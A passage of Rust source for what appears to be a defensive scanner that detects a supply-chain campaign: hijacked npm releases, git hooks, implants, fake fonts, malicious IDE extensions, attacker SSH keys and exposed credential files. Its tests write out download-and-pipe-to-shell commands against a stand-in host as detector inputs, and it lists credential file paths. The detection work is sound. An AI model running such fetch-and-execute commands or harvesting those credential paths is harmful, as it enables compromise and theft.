            v.push(Finding::review(format!(
                "could not read, so it was not checked: {}",
                path.display()
            )));
            continue;
        };
        let body = String::from_utf8_lossy(&bytes);
        let name = path
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or_default();
        let hit = || {
            Finding::hit(
                Kind::Package,
                format!("known-bad package referenced: {}", path.display()),
            )
            .at(path)
            .with_remedy(
                "remove the dependency, delete node_modules and the lockfile entry, reinstall.",
            )
        };
        match ind.manifest_packages(name, &body) {
            ManifestMatch::Clean => {}
            ManifestMatch::Names(names) => {
                found = true;
                for package in &names {
                    v.detail(package);
                }
                v.push(hit());
            }
            ManifestMatch::Unreadable { text_match, .. } => {
                // Never silently clean: the text is matched as 1.x matched
                // it, and the reader is told why.
                if text_match {
                    found = true;
                    v.push(hit());
                }
                v.push(Finding::review(format!(
                    "could not be read as a manifest, so package names were matched as text: {}",
                    path.display()
                )));
            }
        }
        let releases = ind.manifest_releases(name, &body);
        if !releases.is_empty() {
            found = true;
            hijacked(v, path, &releases);
        }
    }

    // node_modules is never walked (ADR-0025). What it has installed is
    // read from a few files by name.
    for dir in &walk.node_modules {
        for (path, releases) in installed_releases(dir, ind) {
            found = true;
            hijacked(v, &path, &releases);
        }
    }

    if !found {
        v.push(Finding::ok(
            "no known-bad package names or releases in manifests or lockfiles",
        ));
    }
}

/// The finding for a file that resolves, pins or is a hijacked release.
fn hijacked(v: &mut Verdict, path: &Path, releases: &[(String, String)]) {
    for (name, version) in releases {
        v.detail(format!("{name} {version}"));
    }
    v.push(
        Finding::hit(
            Kind::HijackedRelease,
            format!("hijacked release of a real package installed: {}", path.display()),
        )
        .at(path)
        .with_remedy(
            "this release of a real package carries the payload. Change it to any other release, delete node_modules and the lockfile entry, reinstall.",
        ),
    );
}

/// The hijacked releases installed in one `node_modules`, each with the file
/// that says so. Read by name, never walked: npm's own record of what it
/// installed, each listed package's `package.json`, and pnpm's store folder
/// for each listed release. The loader file itself is not read; the release
/// is the proof. ADR-0063.
fn installed_releases(dir: &Path, ind: &Indicators) -> Vec<(PathBuf, Vec<(String, String)>)> {
    let mut out = Vec::new();
    if ind.bad_releases.is_empty() {
        return out;
    }
    let mut read = |path: PathBuf, file_name: &str| {
        if let Ok(bytes) = fs::read(&path) {
            let found = ind.manifest_releases(file_name, &String::from_utf8_lossy(&bytes));
            if !found.is_empty() {
                out.push((path, found));
            }
        }
    };
    read(dir.join(".package-lock.json"), "package-lock.json");
    let mut names: Vec<&str> = ind.bad_releases.iter().map(|(n, _)| n.as_str()).collect();
    names.sort_unstable();
    names.dedup();
    for name in names {
        let path = name
            .split('/')
            .fold(dir.to_path_buf(), |p, part| p.join(part))
            .join("package.json");
        read(path, "package.json");
    }
    // pnpm keeps each release in .pnpm/<name, with / as +>@<version>, and a
    // peer suffix after _ or ( when it has peers.
    if let Ok(entries) = fs::read_dir(dir.join(".pnpm")) {
        let mut folders: Vec<PathBuf> = entries.flatten().map(|e| e.path()).collect();
        folders.sort();
        for folder in folders {
            let Some(entry) = folder.file_name().and_then(|n| n.to_str()) else {
                continue;
            };
            let hits: Vec<(String, String)> = ind
                .bad_releases
                .iter()
                .filter(|(name, version)| {
                    let stem = format!("{}@{version}", name.replace('/', "+"));
                    entry.strip_prefix(stem.as_str()).is_some_and(|rest| {
                        rest.is_empty() || rest.starts_with('_') || rest.starts_with('(')
                    })
                })
                .cloned()
                .collect();
            if !hits.is_empty() {
                out.push((folder, hits));
            }
        }
    }
    out
}

/// The git hook check, one `.git` directory at a time, so a scan can read
/// each repository's hooks the moment the walk finds it. ADR-0059.
/// Executable hooks in every `.git/hooks` the walk finds. A stock hook,
/// known by `stock-files.txt`, is counted rather than sent for review.
pub struct GitHooks {
    stock: usize,
}

impl GitHooks {
    pub fn open(host: Option<&dyn Host>, v: &mut Verdict) -> Self {
        v.section("Git configuration and hooks");
        match host {
            Some(host) => host_checks::git_global_config(host, v),
            // The global hooksPath lives in the user's git config, which is
            // host state; under --fs-only it is not read, and the section
            // says so rather than claiming there is none. ADR-0069.
            None => v.push(Finding::info("global core.hooksPath: skipped, --fs-only")),
        }
        Self { stock: 0 }
    }

    pub fn inspect(&mut self, git_dir: &Path, ind: &Indicators, v: &mut Verdict, sink: &mut Sink) {
        for hook in crate::walk::hooks_in(git_dir) {
            if ind.file_has_strong(&hook) {
                let line = sink.take(&hook, "git-hook");
                v.push(
                    Finding::hit(
                        Kind::GitHook,
                        format!("git hook contains an indicator: {}", hook.display()),
                    )
                    .at(&hook)
                    .with_remedy(line),
                );
            } else if fs::read(&hook).is_ok_and(|bytes| ind.stock_hook(&bytes).is_some()) {
                // The hook git-lfs, husky or yorkie writes, and nothing else:
                // it hands over to code checked elsewhere. ADR-0072.
                self.stock += 1;
            } else {
                v.push(
                    Finding::review(format!(
                        "active git hook, verify by hand: {}",
                        hook.display()
                    ))
                    .at(&hook),
                );
            }
        }
    }

    /// Close the section: how many hooks were stock ones, when any were.
    pub fn finish(self, v: &mut Verdict) {
        match self.stock {
            0 => {}
            1 => v.push(Finding::ok(
                "1 git hook is the stock hook git-lfs, husky or yorkie writes",
            )),
            n => v.push(Finding::ok(format!(
                "{n} git hooks are the stock hooks git-lfs, husky or yorkie write"
            ))),
        }
    }
}

pub fn git_hooks(
    walk: &Walk,
    ind: &Indicators,
    host: Option<&dyn Host>,
    v: &mut Verdict,
    sink: &mut Sink,
) {
    let mut check = GitHooks::open(host, v);
    for git_dir in &walk.git_dirs {
        check.inspect(git_dir, ind, v, sink);
    }
    check.finish(v);
}

/// The second-stage implant: known install and persistence paths, plus a hash
/// sweep so a renamed binary is still caught.
///
/// `~` in `implant-paths.txt` expands against the home directory given here,
/// not the process environment, so a scan of a mounted backup can point at the
/// backup's home rather than the running user's.
/// `%LOCALAPPDATA%\X` as a path under a home directory. `None` for a
/// variable that does not live under one.
fn windows_path(home: &Path, line: &str) -> Option<PathBuf> {
    let rest = line.strip_prefix('%')?;
    let (variable, tail) = rest.split_once('%')?;
    let base = match variable.to_ascii_uppercase().as_str() {
        "USERPROFILE" => home.to_path_buf(),
        "LOCALAPPDATA" => home.join("AppData").join("Local"),
        "APPDATA" => home.join("AppData").join("Roaming"),
        "TEMP" | "TMP" => home.join("AppData").join("Local").join("Temp"),
        _ => return None,
    };
    Some(
        tail.split(['\\', '/'])
            .filter(|part| !part.is_empty())
            .fold(base, |path, part| path.join(part)),
    )
}

/// What to run before quarantining a file that is how the implant starts
/// itself. Read from where the file is: a launch agent, a systemd user unit
/// or an autostart entry.
fn stop_first(path: &Path) -> Vec<String> {
    let text = path.display().to_string();
    let quoted = sh_quote(&text);
    if text.contains("/LaunchAgents/") {
        vec![format!(
            "stop it first: launchctl bootout gui/$(id -u) {quoted} 2>/dev/null || launchctl unload {quoted}"
        )]
    } else if text.contains("/systemd/user/") {
        let unit = path
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        vec![
            format!(
                "stop it first: systemctl --user disable --now {}",
                sh_quote(&unit)
            ),
            "and: loginctl disable-linger \"$(whoami)\"".to_string(),
        ]
    } else if text.contains("/autostart/") {
        vec!["it will not start again once this file is quarantined".to_string()]
    } else {
        Vec::new()
    }
}

/// Where the implant check looks beyond the files of the walk.
pub struct ImplantScope<'a> {
    /// The home directory its install paths are under, when there is one.
    pub home: Option<&'a Path>,
    pub ioc_dir: &'a Path,
    /// The machine, for its process table.
    pub host: Option<&'a dyn Host>,
}

/// The second-stage implant where it installs itself, and in the process
/// table. Step 1: it runs by itself. The renamed copy anywhere on the disk is
/// [`known_hashes`], step 3.
pub fn implant_installs(ind: &Indicators, scope: &ImplantScope, v: &mut Verdict, sink: &mut Sink) {
    v.section("Second-stage implant");
    let (home, ioc_dir, host) = (scope.home, scope.ioc_dir, scope.host);
    let mut found = false;

    // The paths the implant installs itself to. They are under the home
    // directory, so `clean`, which is pointed at a repository and nothing
    // else, passes no home and this half does not run.
    let paths = home.and_then(|_| fs::read_to_string(ioc_dir.join("implant-paths.txt")).ok());
    if let (Some(home), Some(text)) = (home, paths) {
        for line in text
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
        {
            let path = if line.starts_with('%') {
                // A Windows path. Read against the home directory given, so
                // that a Windows profile on a backup drive is checked too.
                match windows_path(home, line) {
                    Some(path) => path,
                    None => continue,
                }
            } else {
                match line.strip_prefix("~/") {
                    Some(rest) => home.join(rest),
                    // A path from the root of a Unix system means nothing on
                    // Windows, where it would be read against the current drive.
                    None if cfg!(windows) => continue,
                    // And it is this machine's root, not the disk's: with no
                    // host to read, it is not read. ADR-0069.
                    None if host.is_none() => continue,
                    None => Path::new(line).to_path_buf(),
                }
            };
            if !path.exists() {
                continue;
            }
            found = true;
            let line_out = sink.take(&path, "second-stage-implant");
            let mut finding = Finding::hit(
                Kind::Implant,
                format!("implant artifact present: {}", path.display()),
            )
            .at(&path);
            // Moving the file does not stop what it already started. Said
            // first, because it has to be done first.
            for advice in stop_first(&path) {
                finding = finding.with_remedy(advice);
            }
            v.push(finding.with_remedy(line_out));
        }
    }

    // The process table. The implant sets its own process title, so a match
    // there is a finding even with nothing on disk.
    let Some(host) = host else {
        if !found {
            v.push(Finding::ok(
                "no second-stage implant at its install paths in the home folder (--fs-only: /tmp and the process table not read)",
            ));
        }
        return;
    };
    match host_checks::implant_processes(host, ind, v) {
        ProcessCheck::Running => {}
        ProcessCheck::NoneRunning if !found => {
            v.push(Finding::ok(
                "no second-stage implant at its install paths, and none running",
            ));
        }
        // Not read: the review line above already says so, and "none found"
        // may only be claimed for the half that was looked at.
        ProcessCheck::NotRead if !found => {
            v.push(Finding::ok("no second-stage implant at its install paths"));
        }
        ProcessCheck::NoneRunning | ProcessCheck::NotRead => {}
    }
}

/// The smallest and largest file the hash sweep reads, and the reason it
/// exists: the MicrosoftSystem64 binaries, 67 to 87 MB.
const SWEEP: std::ops::RangeInclusive<u64> = 10 * 1024 * 1024..=300 * 1024 * 1024;

/// Does this file start like a program: ELF, Mach-O (thin in either byte
/// order, or fat) or a Windows PE (`MZ`)? Every known hash the sweep is for is
/// one of these, and equal hashes mean equal bytes, so a file that starts any
/// other way cannot match one. ADR-0059.
pub(crate) fn starts_like_program(first: &[u8]) -> bool {
    const MAGIC: &[&[u8]] = &[
        b"\x7fELF",
        // Mach-O 32 and 64 bit, as written and byte-swapped.
        b"\xfe\xed\xfa\xce",
        b"\xfe\xed\xfa\xcf",
        b"\xce\xfa\xed\xfe",
        b"\xcf\xfa\xed\xfe",
        // Universal (fat) Mach-O, 32 and 64 bit headers, both orders. Java
        // class files share the first; they are hashed too, which costs time
        // and loses nothing.
        b"\xca\xfe\xba\xbe",
        b"\xbe\xba\xfe\xca",
        b"\xca\xfe\xba\xbf",
        b"\xbf\xba\xfe\xca",
        b"MZ",
    ];
    MAGIC.iter().any(|m| first.starts_with(m))
}

fn first_bytes(path: &Path) -> Option<[u8; 4]> {
    first_bytes_of(&mut fs::File::open(path).ok()?)
}

fn first_bytes_of(file: &mut fs::File) -> Option<[u8; 4]> {
    use std::io::Read;
    let mut head = [0u8; 4];
    let mut got = 0;
    while got < head.len() {
        match file.read(head.get_mut(got..)?) {
            Ok(0) => break,
            Ok(n) => got += n,
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => {}
            Err(_) => return None,
        }
    }
    Some(head)
}

/// A renamed implant still hashes the same. Every file of 10 MB to 300 MB
/// that starts like a program is hashed and compared; the rest are passed
/// over unread past their first four bytes. Step 3.
///
/// `hashing` is told (done, of) before each file is hashed, with the findings
/// made since.
pub fn known_hashes(
    walk: &Walk,
    sizes: Option<&Sizes>,
    ind: &Indicators,
    v: &mut Verdict,
    sink: &mut Sink,
    hashing: &mut dyn FnMut(usize, usize, Vec<Finding>),
) {
    v.section("Large files against known hashes");
    let known = &ind.hashes;
    if known.is_empty() {
        v.push(Finding::ok("no known hashes to compare"));
        return;
    }
    let in_range = |path: &&PathBuf| fs::metadata(path).is_ok_and(|m| SWEEP.contains(&m.len()));
    // The pass over the project files has the size of every file it opened;
    // only the rest are asked for here.
    let large: Vec<&PathBuf> = match sizes {
        Some(sizes) => {
            let mut at: Vec<usize> = sizes.sweep.clone();
            at.extend(
                sizes
                    .unknown
                    .iter()
                    .copied()
                    .filter(|n| walk.files.get(*n).as_ref().is_some_and(in_range)),
            );
            at.sort_unstable();
            at.dedup();
            at.iter().filter_map(|n| walk.files.get(*n)).collect()
        }
        None => walk.files.iter().filter(in_range).collect(),
    };
    let programs: Vec<&PathBuf> = large
        .iter()
        .copied()
        .filter(|path| first_bytes(path).is_some_and(|head| starts_like_program(&head)))
        .collect();
    let mut found = false;
    for (n, path) in programs.iter().copied().enumerate() {
        hashing(n, programs.len(), v.take_fresh());
        let Ok(digest) = crate::sha256::file(path) else {
            continue;
        };
        if let Some(label) = known.iter().find(|(h, _)| *h == digest).map(|(_, l)| l) {
            found = true;
            let line_out = sink.take(path, "second-stage-implant");
            v.push(
                Finding::hit(
                    Kind::Implant,
                    format!(
                        "file matches a known implant hash ({label}): {}",
                        path.display()
                    ),
                )
                .at(path)
                .with_remedy(line_out),
            );
        }
    }
    hashing(programs.len(), programs.len(), v.take_fresh());
    if !found {
        v.push(Finding::ok(
            "no file under the scanned paths matches a known implant hash",
        ));
    }
    v.note(format!(
        "Hashed {} of the {} files of 10 MB to 300 MB: the ones that start like a program. Every known hash of that size is a program, so the others cannot match.",
        programs.len(),
        large.len()
    ));
}

/// The propagation script the campaign drops to spread to other remotes.
pub fn propagation(walk: &Walk, v: &mut Verdict, sink: &mut Sink) {
    v.section("Propagation artifact temp_auto_push.bat");
    let mut found = false;
    for path in walk.by_name(is_propagation_script) {
        found = true;
        let line = sink.take(path, "propagation-script");
        v.push(
            Finding::hit(
                Kind::Propagation,
                format!("propagation script present: {}", path.display()),
            )
            .at(path)
            .with_remedy(line),
        );
    }
    if !found {
        v.push(Finding::ok("temp_auto_push.bat not found"));
    }
}

fn is_propagation_script(name: &str) -> bool {
    name == "temp_auto_push.bat" || name == "config.bat"
}

/// Files whose name alone is an indicator in `ioc/filenames.txt`, such as a
/// fake font renamed to `.llf`. 1.x matched these names in a path scan and in
/// a GitHub scan; `remote.rs` carries the GitHub side and this the path side.
/// A file check, so it runs with `--fs-only` too. The propagation script is
/// left to its own check, which says what it is.
pub fn named_files(walk: &Walk, ind: &Indicators, v: &mut Verdict, sink: &mut Sink) {
    v.section("Files named as indicators");
    // A file another check already reported, the implant at its install path
    // for one, is reported once and quarantined once.
    let reported: Vec<PathBuf> = v.findings().filter_map(|f| f.path.clone()).collect();
    let mut named = false;
    for path in &walk.files {
        if reported.iter().any(|p| p == path) {
            continue;
        }
        let is_script_name = path
            .file_name()
            .and_then(|n| n.to_str())
            .is_some_and(is_propagation_script);
        // Matched on the path with forward slashes, as the patterns are
        // written, so a Windows path is read the same way.
        let text = path.to_string_lossy().replace('\\', "/");
        if is_script_name {
            continue;
        }
        if !ind.is_bad_filename(&text) {
            // A name legitimate projects can have too: a look, not a verdict.
            // ADR-0048.
            if ind.is_review_filename(&text) {
                let name = path.file_name().map_or_else(
                    || text.clone(),
                    |n| crate::verdict::clean(&n.to_string_lossy()),
                );
                v.push(
                    Finding::review(format!(
                        "file name the campaign also uses ({name}), verify by hand: {}",
                        path.display()
                    ))
                    .at(path),
                );
            }
            continue;
        }
        named = true;
        let line = sink.take(path, "named-file");
        v.push(
            Finding::hit(
                Kind::NamedFile,
                format!("file named as an indicator: {}", path.display()),
            )
            .at(path)
            .with_remedy(line),
        );
    }
    if !named {
        v.push(Finding::ok("no file named as an indicator"));
    }
}

/// Editor extensions, which is how the campaign most often arrives.
///
/// Scoped to the extension directories given, and matched on content. The
/// weak list is deliberately not used here: a bundled extension legitimately
/// contains "folderOpen", which is a codicon name, and matching it produces
/// pages of noise.
pub fn extensions(dirs: &[PathBuf], ind: &Indicators, v: &mut Verdict, sink: &mut Sink) {
    v.section("IDE extensions");
    let mut any_dir = false;
    let mut found = false;

    for dir in dirs {
        if !dir.is_dir() {
            continue;
        }
        any_dir = true;
        // Nothing is pruned here. An extension ships its dependencies inside
        // its own node_modules, and that is as good a place for a payload as
        // any. The project walk prunes node_modules because a project's
        // dependencies are caught by name from its lockfile; an installed
        // extension has no lockfile to catch them from.
        let everything = crate::walk::Options {
            prune: &[],
            skip: None,
            skip_file: None,
        };
        let w = crate::walk::walk_with(std::slice::from_ref(dir), &everything);
        let mut flagged: Vec<PathBuf> = Vec::new();
        // Files that name a campaign host or address and carry no confirmed
        // indicator, with what they name.
        let mut naming: Vec<(&Path, Vec<&str>)> = Vec::new();

        for file in w.by_name(|n| {
            [".js", ".mjs", ".cjs", ".ts", ".json", ".map"]
                .iter()
                .any(|e| n.ends_with(e))
        }) {
            let Ok(bytes) = fs::read(file) else {
                continue;
            };
            let text = String::from_utf8_lossy(&bytes);
            if !ind.has_strong(&text) {
                // The weak list is useless in an extension bundle: one
                // legitimately contains "folderOpen" and "windowsHide". Only
                // the campaign's own infrastructure is worth a human's time.
                let named = ind.infrastructure_named(&text);
                if !named.is_empty() {
                    naming.push((file, named));
                }
                continue;
            }
            // Report the extension, not every file inside it.
            let ext_root = file
                .strip_prefix(dir)
                .ok()
                .and_then(|r| r.components().next())
                .map(|c| dir.join(c.as_os_str()));
            if let Some(root) = ext_root {
                if !flagged.contains(&root) {
                    flagged.push(root);
                }
            }
        }

        // An extension already confirmed is not also listed for review.
        naming.retain(|(file, _)| !flagged.iter().any(|root| file.starts_with(root)));
        for (file, named) in naming.iter().take(20) {
            v.push(
                Finding::review(format!(
                    "extension references campaign infrastructure ({}): {}",
                    named.join(" "),
                    file.display()
                ))
                .at(file),
            );
        }

        for root in flagged {
            found = true;
            let line = sink.take(&root, "ide-extension");
            v.push(
                Finding::hit(
                    Kind::Extension,
                    format!("extension contains an indicator: {}", root.display()),
                )
                .at(&root)
                .with_remedy(line),
            );
        }
    }

    if !any_dir {
        v.push(Finding::ok("no IDE extension directories found"));
        return;
    }
    if !found {
        v.push(Finding::ok("no IDE extension contains an indicator"));
    }

    // What changed lately, by name, in the report. Inventory and not a
    // finding: an extension updates itself, and the one to worry about is the
    // one nobody remembers installing.
    const RECENT_DAYS: u64 = 60;
    let cutoff = std::time::SystemTime::now()
        .checked_sub(std::time::Duration::from_secs(RECENT_DAYS * 86_400));
    let mut recent = 0usize;
    for dir in dirs {
        let Ok(entries) = fs::read_dir(dir) else {
            continue;
        };
        let mut names: Vec<String> = entries
            .flatten()
            .filter(|e| e.file_type().is_ok_and(|t| t.is_dir()))
            .filter(|e| {
                let changed = e.metadata().and_then(|m| m.modified()).ok();
                matches!((changed, cutoff), (Some(changed), Some(cutoff)) if changed >= cutoff)
            })
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        names.sort_unstable();
        recent += names.len();
        for name in names {
            v.note(format!("    {name}"));
        }
    }
    if recent > 0 {
        v.push(Finding::info(format!(
            "{recent} extension{} installed or updated in the last {RECENT_DAYS} days. Names are in the report; check any you did not install yourself.",
            if recent == 1 { "" } else { "s" }
        )));
    }
}

/// SSH keys the campaign adds to `~/.ssh/authorized_keys` so that it can log
/// in after the implant is gone. Each key is matched on its own fields, the
/// comment or the key itself, never on the whole line, which also holds
/// options. The file holds the owner's own keys, so it is never moved or
/// edited: the line is named and removed by hand. ADR-0049.
pub fn ssh_keys(home: &Path, ind: &Indicators, v: &mut Verdict) {
    v.section("SSH keys that let someone in");
    let path = home.join(".ssh").join("authorized_keys");
    let text = match fs::read(&path) {
        Ok(bytes) => String::from_utf8_lossy(&bytes).into_owned(),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            v.push(Finding::ok("no ~/.ssh/authorized_keys"));
            return;
        }
        Err(e) => {
            v.push(Finding::review(format!(
                "could not read, so it was not checked: {} ({e})",
                path.display()
            )));
            return;
        }
    };
    let is_key_type =
        |f: &&str| f.starts_with("ssh-") || f.starts_with("ecdsa-") || f.starts_with("sk-");
    let (mut keys, mut found) = (0usize, false);
    for (n, line) in text.lines().enumerate() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let fields: Vec<&str> = line.split_whitespace().collect();
        let Some(at) = fields.iter().position(is_key_type) else {
            continue;
        };
        keys += 1;
        let key = fields.get(at + 1).copied().unwrap_or_default();
        let comment = fields
            .get(at + 2..)
            .map(|c| c.join(" "))
            .unwrap_or_default();
        if let Some(known) = ind.ssh_keys.iter().find(|k| **k == comment || *k == key) {
            found = true;
            v.push(
                Finding::hit(
                    Kind::SshKey,
                    format!(
                        "an SSH key known from the campaign is allowed to log in ({}): {}, line {}",
                        crate::verdict::clean(known),
                        path.display(),
                        n + 1
                    ),
                )
                .at(&path)
                .with_remedy(
                    "Remove that line by hand. It lets the attacker log in over SSH even after the implant is gone.",
                ),
            );
        }
    }
    if !found {
        v.push(Finding::ok(format!(
            "{}: {}, none known from the campaign",
            path.display(),
            if keys == 1 {
                "1 key".to_string()
            } else {
                format!("{keys} keys")
            }
        )));
    }
}

/// What would have to be changed if anything else here is a confirmed
/// finding: private keys and credential files in the home directory, and
/// `.env` files under the scanned paths.
///
/// Inventory, never a finding. Owning an SSH key is not suspicious and a
/// `.pub` file is not a credential. Only paths are listed, and only in the
/// report: nothing is read, so nothing can be printed.
pub fn credentials(walk: &Walk, home: Option<&Path>, v: &mut Verdict) {
    v.section(if home.is_some() {
        "Credential surface on this machine"
    } else {
        "Credential surface under the scanned paths"
    });
    let mut files: Vec<PathBuf> = Vec::new();
    if let Some(home) = home {
        if let Ok(entries) = fs::read_dir(home.join(".ssh")) {
            let mut keys: Vec<PathBuf> = entries
                .flatten()
                .map(|e| e.path())
                .filter(|p| {
                    p.file_name()
                        .and_then(|n| n.to_str())
                        .is_some_and(|n| n.starts_with("id_") && !n.ends_with(".pub"))
                })
                .collect();
            keys.sort();
            files.extend(keys);
        }
        files.extend(
            [
                ".aws/credentials",
                ".config/gcloud/credentials.db",
                ".docker/config.json",
                ".kube/config",
                ".netrc",
                "_netrc",
            ]
            .iter()
            .map(|p| home.join(p))
            .filter(|p| p.exists()),
        );
    }
    let env: Vec<&PathBuf> = walk.by_name(|n| n.starts_with(".env")).collect();
    for file in files.iter().chain(env.iter().copied()) {
        v.note(format!("  credential material: {}", file.display()));
    }
    if files.is_empty() && env.is_empty() {
        v.push(Finding::ok(
            "no credential files found under the scanned paths",
        ));
        return;
    }
    let count =
        |n: usize, one: &str, many: &str| format!("{n} {}", if n == 1 { one } else { many });
    v.push(Finding::info(format!(
        "{} and {} under the scanned paths.",
        count(
            files.len(),
            "private key or credential file",
            "private key or credential files"
        ),
        count(env.len(), ".env file", ".env files")
    )));
    v.push(Finding::info(
        "None of this is a finding. It is the list to change if anything else was a HIT.",
    ));
    v.push(Finding::info("Full paths are in the report file."));
}

#[cfg(test)]
#[allow(clippy::expect_used, clippy::unwrap_used, clippy::indexing_slicing)]
mod tests {
    use super::*;

    #[test]
    fn a_launcher_shape_is_node_on_a_non_script_or_a_download_piped_to_a_shell() {
        let node = |c: &str| match launcher_shape(c) {
            Some(Launcher::NodeOnNonScript(f)) => Some(f),
            _ => None,
        };
        assert_eq!(
            node("node ./public/fonts/fa-solid-400.woff2").as_deref(),
            Some("./public/fonts/fa-solid-400.woff2")
        );
        assert_eq!(
            node("node --no-warnings assets/icons.dat").as_deref(),
            Some("assets/icons.dat")
        );
        assert_eq!(
            node("cmd /c \"node.exe public\\x.lfk\"").as_deref(),
            Some("public\\x.lfk")
        );
        for ordinary in [
            "node scripts/dev.js",
            "node ./server.mts",
            "node -e \"console.log(1)\"",
            "node -i",
            "node android/service",
            "npm run watch",
            "nodemon index.dat",
        ] {
            assert!(launcher_shape(ordinary).is_none(), "{ordinary}");
        }
        for piped in [
            "curl -fsSL https://x.test/a.sh | bash",
            "wget -qO- https://x.test/a | sudo sh",
            "irm https://x.test/a.ps1 | iex",
        ] {
            assert!(
                matches!(launcher_shape(piped), Some(Launcher::PipeToShell)),
                "{piped}"
            );
        }
        for not_piped in [
            "curl -o a.sh https://x.test/a.sh",
            "cat a | bash",
            "curl https://x.test | jq .",
        ] {
            assert!(launcher_shape(not_piped).is_none(), "{not_piped}");
        }
    }

    #[test]
    fn padding_is_80_blanks_then_code_on_one_line() {
        let at = |pad: &str| padded_code(&format!("a = 1\nexport {{}};{pad}run()\n"));
        assert_eq!(at(&" ".repeat(80)), Some((2, 80, "spaces")));
        assert_eq!(at(&"\t".repeat(131)), Some((2, 131, "tabs")));
        assert_eq!(at(&" \t".repeat(50)), Some((2, 100, "blank characters")));
        assert_eq!(at(&" ".repeat(79)), None);
        // Trailing blanks are not code after padding.
        assert_eq!(padded_code(&format!("x{}\n", " ".repeat(300))), None);
        // A carriage return ends the run.
        assert_eq!(
            padded_code(&format!("{}\r{}y\n", " ".repeat(60), " ".repeat(60))),
            None
        );
    }

    #[test]
    fn a_payload_in_an_extension_s_own_node_modules_is_found() {
        // The shell greps the whole extension directory. The first Rust
        // version reused the project walk, which never enters node_modules,
        // and so could not see a payload in an extension's bundled dependency.
        let dir = std::env::temp_dir().join(format!("prc-ext-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let exts = dir.join("extensions");
        let dep = exts.join("publisher.helper-1.0.0/node_modules/dep");
        fs::create_dir_all(&dep).expect("mkdir");
        fs::write(dep.join("index.js"), "module.exports = 'MARKER-ALPHA'\n").expect("write");
        fs::create_dir_all(exts.join("publisher.fine-2.0.0")).expect("mkdir");
        fs::write(
            exts.join("publisher.fine-2.0.0/extension.js"),
            "exports.activate = () => {}\n",
        )
        .expect("write");

        let ind = Indicators {
            strong: vec!["MARKER-ALPHA".into()],
            ..Indicators::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        extensions(&[exts], &ind, &mut v, &mut Sink::Dry(&q));

        let hits: Vec<&str> = v
            .findings()
            .filter(|f| f.level == crate::verdict::Level::Hit)
            .map(|f| f.message.as_str())
            .collect();
        assert_eq!(hits.len(), 1, "{hits:?}");
        assert!(
            hits[0].ends_with("publisher.helper-1.0.0"),
            "the extension, not the file: {hits:?}"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    fn scratch(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("prc-checks-{}-{name}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("mkdir");
        dir
    }

    fn put(path: &Path, body: &str) {
        fs::create_dir_all(path.parent().expect("parent")).expect("mkdir");
        fs::write(path, body).expect("write");
    }

    #[test]
    fn a_small_file_known_by_its_hash_is_confirmed_in_each_check_that_reads_it() {
        // Harmless bytes stand in for the published files: what is under
        // test is that a check which reads a file compares its hash, at any
        // size. Nothing here is an indicator string.
        let dir = scratch("known-hash");
        let tasks = dir.join("repo/.vscode/tasks.json");
        let font = dir.join("repo/public/fonts/fa-solid-400.woff2");
        let config = dir.join("repo/postcss.config.mjs");
        let other_tasks = dir.join("other/.vscode/tasks.json");
        put(&tasks, "{\"version\":\"2.0.0\",\"tasks\":[]}\n");
        // Starts like a real font, so only the hash can catch it.
        put(&font, "wOF2 not really a font\n");
        put(&config, "export default { plugins: {} }\n");
        // Same name, different bytes: not known, and no folderOpen, so silent.
        put(&other_tasks, "{\"version\":\"2.0.0\"}\n");
        let known = |path: &Path, label: &str| {
            (crate::sha256::file(path).expect("hash"), label.to_string())
        };
        let ind = Indicators {
            strong: vec!["MARKER-ALPHA".into()],
            hashes: vec![
                known(&tasks, "tasks.json fixture"),
                known(&font, "font fixture"),
                known(&config, "config fixture"),
            ],
            ..Indicators::default()
        };
        let walk = Walk {
            files: vec![tasks.clone(), font.clone(), config.clone(), other_tasks],
            ..Walk::default()
        };
        let q = Quarantine::<DryRun>::new(dir.join("q"));
        let mut v = Verdict::new();
        tasks_json(&walk, &ind, &mut v, &mut Sink::Dry(&q));
        fonts(&walk, &ind, &mut v, &mut Sink::Dry(&q));
        build_configs(
            &walk,
            &ind,
            OnInfectedConfig::Strip,
            &mut v,
            &mut Sink::Dry(&q),
        );

        let hits: Vec<(Option<Kind>, &str)> = v
            .findings()
            .filter(|f| f.level == crate::verdict::Level::Hit)
            .map(|f| (f.kind, f.message.as_str()))
            .collect();
        assert_eq!(hits.len(), 3, "{hits:?}");
        assert!(hits.iter().any(|(k, m)| *k == Some(Kind::TasksJson)
            && m.starts_with("tasks.json matches a known campaign file (tasks.json fixture): ")));
        assert!(hits.iter().any(|(k, m)| *k == Some(Kind::FakeFont)
            && m.starts_with("font file matches a known campaign file (font fixture): ")));
        assert!(hits
            .iter()
            .any(|(k, m)| *k == Some(Kind::Config { strippable: false })
                && m.starts_with("config file matches a known campaign file (config fixture): ")));
        // None of the three is a sign that the payload ran on this machine.
        assert!(hits.iter().all(|(k, _)| !k.is_some_and(Kind::ran_here)));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn truetype_and_opentype_fonts_are_read_and_a_large_one_only_by_its_head() {
        let dir = scratch("truetype");
        let fake = dir.join("repo/public/fonts/fa-solid-300.ttf");
        let upper = dir.join("repo/public/fonts/BRAND.TTF");
        let real = dir.join("repo/public/fonts/inter.ttf");
        let otf = dir.join("repo/public/fonts/inter.otf");
        let mac = dir.join("repo/public/fonts/apple.ttf");
        let big = dir.join("repo/public/fonts/cjk.ttf");
        put(&fake, "(function(){})();\n");
        put(&upper, "var a = 1;\n");
        fs::create_dir_all(real.parent().expect("parent")).expect("mkdir");
        fs::write(&real, b"\x00\x01\x00\x00 rest of a font").expect("write");
        fs::write(&otf, b"OTTO rest of a font").expect("write");
        fs::write(&mac, b"true rest of a font").expect("write");
        // Over the limit, starts like a font: read for its head, never
